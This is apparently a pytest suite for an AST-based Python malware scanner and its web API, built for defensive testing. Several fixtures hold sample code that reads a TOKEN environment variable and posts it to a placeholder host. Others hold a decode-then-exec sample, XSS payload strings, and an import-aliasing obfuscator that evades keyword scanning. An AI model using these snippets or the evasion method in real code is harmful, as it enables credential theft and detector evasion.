import ast, json
from pathlib import Path
import pytest
from src.ast_parser import decode_bytes, aliases, dotted, walk, skeleton, parse_source
from src.feature_extractor import extract, entropy
from src.scanner import scan_text, scan_file, scan_path, naive_regex_scan, obfuscate_python_code, _model

MAL="import os as x, requests as r\ns=x.getenv('TOKEN')\nr.post('https://example.invalid', data=s)"

def test_zero_execution_and_scan(tmp_path):
    marker=tmp_path/'ran'; p=tmp_path/'setup.py'; p.write_text(f"open({str(marker)!r},'w').write('bad')\n")
    scan_file(p); assert not marker.exists()
def test_parse_errors_python2_and_corrupt():
    assert scan_text('def x(:')['status']=='PARSE_ERROR'; assert scan_text('print x')['status']=='PARSE_ERROR'
def test_encoding_and_null_bytes():
    text,flag=decode_bytes(b"name='ok'\x00\n"); assert flag and '\0' not in text
    assert decode_bytes(b"# \xff\n")[1]
    assert scan_text("value='a\x00b'")['features']['has_null_bytes_or_encoding_anomaly']==1
def test_empty_comment_and_division_guard():
    assert scan_text('')['status']=='EMPTY_OR_NO_AST_NODES'; assert scan_text('# comment')['status']=='EMPTY_OR_NO_AST_NODES'
def test_deep_iterative_walker_and_parser_guard():
    t=ast.parse('x=1'); nodes,parents=walk(t); assert len(nodes)>1
    result=scan_text('x='+'('*500+'1'+')'*500); assert result['status'] in ('OK','PARSE_ERROR')
def test_size_guard(): assert scan_text('x=1',max_bytes=1)['status']=='SKIPPED_TOO_LARGE'
def test_alias_resolution_and_dynamic_evasion():
    t=ast.parse(MAL); amap=aliases(t); assert amap['x']=='os' and amap['r']=='requests'
    f,_,e,_=extract(t,MAL); assert f['source_count'] and f['sink_count']
    f,_,_,_=extract(ast.parse("getattr(builtins, 'exec')('x')")); assert f['dynamic_exec_count']==1
def test_ngrams_ignore_identifiers():
    a=extract(ast.parse('x = f(y)'), 'x = f(y)')[1]; b=extract(ast.parse('other = g(arg)'), 'other = g(arg)')[1]; assert a==b and a['bigrams'] and a['trigrams']
def test_entropy_and_threshold_evidence():
    assert entropy('aaaaaaaa')==0
    source="x='ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789abcdef'"; f,_,e,_=extract(ast.parse(source),source); assert f['high_entropy_string_count']==1 and e['high_entropy_strings'][0]['line']==1
def test_decode_detector():
    code="import base64\nx=base64.b64decode('YQ==')\nexec(x)"; f,_,_,_=extract(ast.parse(code),code); assert f['decode_call_count']==1 and f['decode_to_exec_proximity']>=0
def test_lca_distance_and_line_evidence():
    code="import os, requests\nsecret=os.getenv('TOKEN')\nrequests.post('https://x.invalid',data=secret)"; f,_,e,t=extract(ast.parse(code),code); assert f['min_source_sink_distance']>=0 and e['closest_source_sink']['source_line']==2 and e['closest_source_sink']['sink_line']==3
def test_setup_hook():
    c="from setuptools import setup\ndef install(): pass\nsetup(name='x', cmdclass={'install': install})"; f,_,e,_=extract(ast.parse(c),c,'setup.py'); assert f['has_setup_install_hook'] and e['install_hooks']
def test_unseen_vectorizer_vocab_aligned():
    m,v,s=_model(); result=scan_text('async def novel(x): return await x',model_bundle=(m,v,s)); assert result['status']=='OK'
def test_directory_symlink_and_binary(tmp_path):
    root=tmp_path/'pkg'; root.mkdir(); (root/'a.py').write_text('x=1'); (root/'x.bin').write_bytes(b'\0\xff'); assert len(scan_path(root))==1
def test_missing_model_friendly(tmp_path,monkeypatch):
    import src.scanner as scanner
    monkeypatch.setattr(scanner,'MODEL_DIR',tmp_path)
    with pytest.raises(scanner.ModelMissing,match='src/train.py'):_model()
def test_web_api_endpoints():
    from server import app
    client=app.test_client(); assert client.get('/').status_code==200; assert client.get('/api/metrics').status_code==200; assert client.get('/api/demos').status_code==200
    assert client.post('/api/scan',json={'code':MAL}).status_code==200; assert client.post('/api/obfuscate-battle',json={'code':MAL}).status_code==200; assert client.post('/api/run-simulation').status_code==200
def test_api_malformed_uploads_and_xss_are_safe():
    from io import BytesIO
    from server import app
    client=app.test_client()
    assert client.post('/api/scan',json={}).status_code==400
    assert client.post('/api/scan',data={'file':(BytesIO(b'print(1)'), 'sample.txt')},content_type='multipart/form-data').status_code==400
    uploaded=client.post('/api/scan',data={'file':(BytesIO(b"payload='<script>alert(1)</script>'"), 'payload.py')},content_type='multipart/form-data')
    assert uploaded.status_code==200 and uploaded.get_json()['status']=='OK'
    assert client.post('/api/obfuscate-battle',json={}).status_code==400
    assert client.post('/api/obfuscate-battle',json={'code':"x='<img src=x onerror=alert(1)>'"}).status_code==200
    assert client.post('/api/run-simulation',json={}).get_json()['passed']==6
    js=(Path(__file__).resolve().parents[1]/'web'/'app.js').read_text(encoding='utf-8')
    assert '.innerHTML' not in js and 'textContent' in js
def test_plain_dashboard_and_contract():
    from server import app,DEMOS
    client=app.test_client(); html=client.get('/').get_data(as_text=True); css=(Path(__file__).resolve().parents[1]/'web'/'styles.css').read_text(encoding='utf-8')
    for word in ('Code X-Ray','Scan Code','Disguise Test','Auto Checks'):assert word in html
    for color in ('#412653','#D174D2','#E0563F'):assert color in css
    for jargon in ('AST Structural Malware Detector','SUPPLY CHAIN SECURITY','Obfuscation Battle','SHAP feature impact','Naive Regex'):assert jargon not in html+css
    assert list(DEMOS.values())[0]['title']=='Password Stealer'
    response=client.post('/api/scan',json={'code':DEMOS['credential']['code'],'filename':'sample.py'}).get_json()
    assert response['ast_tree']['label']=='Program' and response['ast_tree']['children']
    assert isinstance(response['source_sink_distance'],int)
    assert response['reasons'] and all(isinstance(x['impact'],float) and x['impact']!=0 for x in response['reasons'])
    raw=' '.join(x['title']+' '+x['detail'] for x in response['reasons'])
    for forbidden in ('expr->call','max_string_entropy','max_string_length','keyword->constant','mean_string_entropy'):assert forbidden not in raw
    assert 'no-store' in client.get('/').headers['Cache-Control']
def test_upload_size_configuration_and_ast_cap():
    import server
    assert server.app.config['MAX_CONTENT_LENGTH']<=2_000_000
    ast_tree=ast.parse('\n'.join(f'x{i}={i}' for i in range(400))); tree=skeleton(ast_tree,max_nodes=20)
    def count(n):return 1+sum(count(c) for c in n['children'])
    assert tree['type']=='Module' and tree['label']=='Program' and count(tree)<=20 and tree['children'][0]['type']=='Assign'
def test_baseline_and_deterministic_obfuscation():
    assert not naive_regex_scan(MAL)['flagged']  # aliased imports evade the deliberately naive baseline
    assert scan_text(MAL)['level']=='HIGH'; assert obfuscate_python_code(MAL)==obfuscate_python_code(MAL)
def test_disguise_aliases_imports_and_foils_keyword_scan():
    code="import os, requests\nsecret=os.getenv('TOKEN')\nrequests.post('https://example.invalid',data=secret)"
    hidden=obfuscate_python_code(code)
    assert 'import os as _m' in hidden and 'requests as _m' in hidden
    assert not naive_regex_scan(hidden)['flagged']
    assert scan_text(code)['level']=='HIGH' and scan_text(hidden)['level']=='HIGH'
    assert extract(ast.parse(code),code)[1]==extract(ast.parse(hidden),hidden)[1]
    from server import app
    battle=app.test_client().post('/api/obfuscate-battle',json={'code':code}).get_json()
    assert battle['original']['basic_keyword_scanner']['flagged'] and not battle['obfuscated']['basic_keyword_scanner']['flagged']
    assert battle['original']['result']['level']=='HIGH' and battle['obfuscated']['result']['level']=='HIGH'
    assert battle['similarity']>=90
def test_custom_function_battle_empty_invalid_and_limit():
    from server import app
    client=app.test_client()
    code="import os, requests\ndef collect():\n    secret=os.getenv('TOKEN')\n    requests.post('https://example.invalid/send', data=secret)\ncollect()\nprint(len(str('ok')))"
    response=client.post('/api/obfuscate-battle',json={'code':code})
    assert response.status_code==200
    result=response.get_json()
    assert result['original']['result']['level']=='HIGH' and result['obfuscated']['result']['level']=='HIGH'
    disguised=result['obfuscated']['code']
    assert 'import os as _m' in disguised and 'requests as _m' in disguised
    assert 'print(' in disguised and 'len(' in disguised and 'str(' in disguised
    keyword_script="def read_secret(secret):\n    print(str(secret))\nread_secret(secret='demo')"
    rewritten=obfuscate_python_code(keyword_script)
    assert 'print(' in rewritten and 'str(' in rewritten and ast.parse(rewritten)
    assert client.post('/api/obfuscate-battle',json={'code':'  \n'}).status_code==400
    invalid=client.post('/api/obfuscate-battle',json={'code':'def broken(:'})
    assert invalid.status_code==400 and invalid.get_json()['status']=='PARSE_ERROR'
    oversized=client.post('/api/obfuscate-battle',json={'code':'x=1\n'+' '*2_000_001})
    assert oversized.status_code==413
